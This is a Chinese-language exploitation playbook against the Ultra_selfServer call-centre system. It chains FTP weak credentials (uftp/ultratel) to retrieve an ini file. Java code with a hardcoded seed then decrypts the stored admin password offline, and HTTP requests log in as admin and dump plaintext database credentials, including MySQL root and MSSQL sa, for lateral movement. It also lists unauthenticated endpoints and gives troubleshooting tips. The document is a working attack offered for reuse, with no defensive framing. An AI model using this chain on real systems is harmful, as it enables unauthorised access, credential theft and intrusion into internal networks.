# Ultra_selfServer 管理口令离线还原 + admin 接管 + 数据源明文凭据回显

## 前置条件
- FTP 弱凭据可读（详见库条目 ultra-selfserver-ftp-retr-ultracrm-ini-admin-pwd-datasource）：
  - ftp TARGET:21，uftp/ultratel
  - RETR /home/ToneThink_v700/Ultra_selfServer/data/UltraCRM.ini（~694B）
  - 同路径可取 ctsTools-4.1.0.jar、Ultra_selfServer-6.0.0.so 供字节码核对
- 任意 JDK（SHA1PRNG 派生跨 JDK 版本一致，JDK17 实测可用）
- 目标 Ultra_selfServer 管理端口可达（本例 TARGET:17560，Spring Boot）

## 1) 提取密文
ini 中：
[LOGIN] LOGIN_UID=admin / LOGIN_PWD=<base64密文>
[AGENT] DATA_PWD_CDR=<base64密文>（已知明文对：UltraTel@5266）等

## 2) 离线解密（my_Encode.DesDecrypt 复刻）
算法（jar 字节码证实）：
- KeyGenerator.getInstance("AES") + SecureRandom.getInstance("SHA1PRNG")，setSeed(DecryptKey.getBytes())
- kgen.init(128, sr) 生成密钥
- Cipher.getInstance("AES") → 即 AES/128/ECB/PKCS5Padding，Base64 解码后 decrypt

调用侧硬编码 DecryptKey = "bjqxbjqx"（Ultra_selfServer jar 内 com/CallThink/base/a/d.class 的 pwd_decode 调用点实证）。

复刻 Java：
```java
// DesUtil.java —— 复刻 ctsTools my_Encode.DesDecrypt
import javax.crypto.Cipher; import javax.crypto.KeyGenerator; import javax.crypto.SecretKey;
import javax.crypto.spec.SecretKeySpec; import java.security.SecureRandom; import java.util.Base64;
public class DesUtil {
  static byte[] initKey(String seed) throws Exception {
    KeyGenerator kg = KeyGenerator.getInstance("AES");
    SecureRandom sr = SecureRandom.getInstance("SHA1PRNG");
    sr.setSeed(seed.getBytes());
    kg.init(128, sr);
    SecretKey k = kg.generateKey();
    return k.getEncoded();
  }
  public static String decrypt(String ctB64, String seed) throws Exception {
    Cipher c = Cipher.getInstance("AES");
    c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(initKey(seed), "AES"));
    return new String(c.doFinal(Base64.getDecoder().decode(ctB64)));
  }
  public static void main(String[] a) throws Exception {
    System.out.println(decrypt(a[0], "bjqxbjqx"));
  }
}
// javac DesUtil.java && java DesUtil 5Vi3o+V6GNmDJefhO3/YBA==  →  ULTRATEL
```
判据：先用已知明文对校验（DATA_PWD_CDR 密文解出 UltraTel@5266 即算法复刻正确）；注意 [AGENT] 段里等于 UltraTel@5266 的那条约是 DATA_PWD_CDR，别拿 DATA_PWD_RPT 当验证对。

## 3) 登录管理台
POST /sys/login/verification HTTP/1.1
Host: TARGET:17560
Content-Type: application/json

{"uid":"admin","pwd":"<解出的明文>"}
→ {"ret":"OK","data":{"RET":"OK","UNAME":"管理员","GHID":"admin","TOKEN":"<JWT HS256, exp ~14d>"}}

## 4) 读全套数据源明文凭据
GET /ut_admin/get_config/DataBase HTTP/1.1
Host: TARGET:17560
token: <JWT>

→ 回显 data_pwd_crm / data_pwd / data_pwd_cdr / data_pwd_rpt、data_host_crm（host:port:mysql）、data_base_* 等全量，可拿到内网 MySQL root 与 MSSQL sa 明文口令，转内网横向（权威业务库即 data_base_crm 指向的库）。

## 5) 免鉴权/写面（jar 静态枚举）
- /bus/addOldData/{action}、/bus/saveLog —— @PassToken 零鉴权（addOldData 走 CustomReportClient 同步话务统计表）
- /ut_admin/set_config/{DataBase,agentConfig} —— admin 会话下可写配置
- 数据面注意：管理面仅话务/外呼统计（CRM_CUSTOM_REPORT_* 表），不含业务客户明细；九字段级用户数据需直连其 CRM 库（见 get_config 拿到的凭据）。

## 失败常见原因
- ctsTools 换代改了 my_Encode 算法或硬编码种子被轮换（bjqxbjqx 失效）→ 需重新逆向新 jar 调用点
- [LOGIN] 段口令被改密 → 解出的旧口令登录返回非 OK，重取 ini 看密文是否变化
- SHA1PRNG 派生不一致 → 换 JDK 版本（Windows/IBM JRE 派生可能不同，Sun/Oracle/OpenJDK 系一致）
- 登录 OK 但 get_config 401 → token 头拼写（header 名就是小写 token），或 JWT 过期重登

## 证伪条件
算法/种子/口令三者任一变动，本复现作废。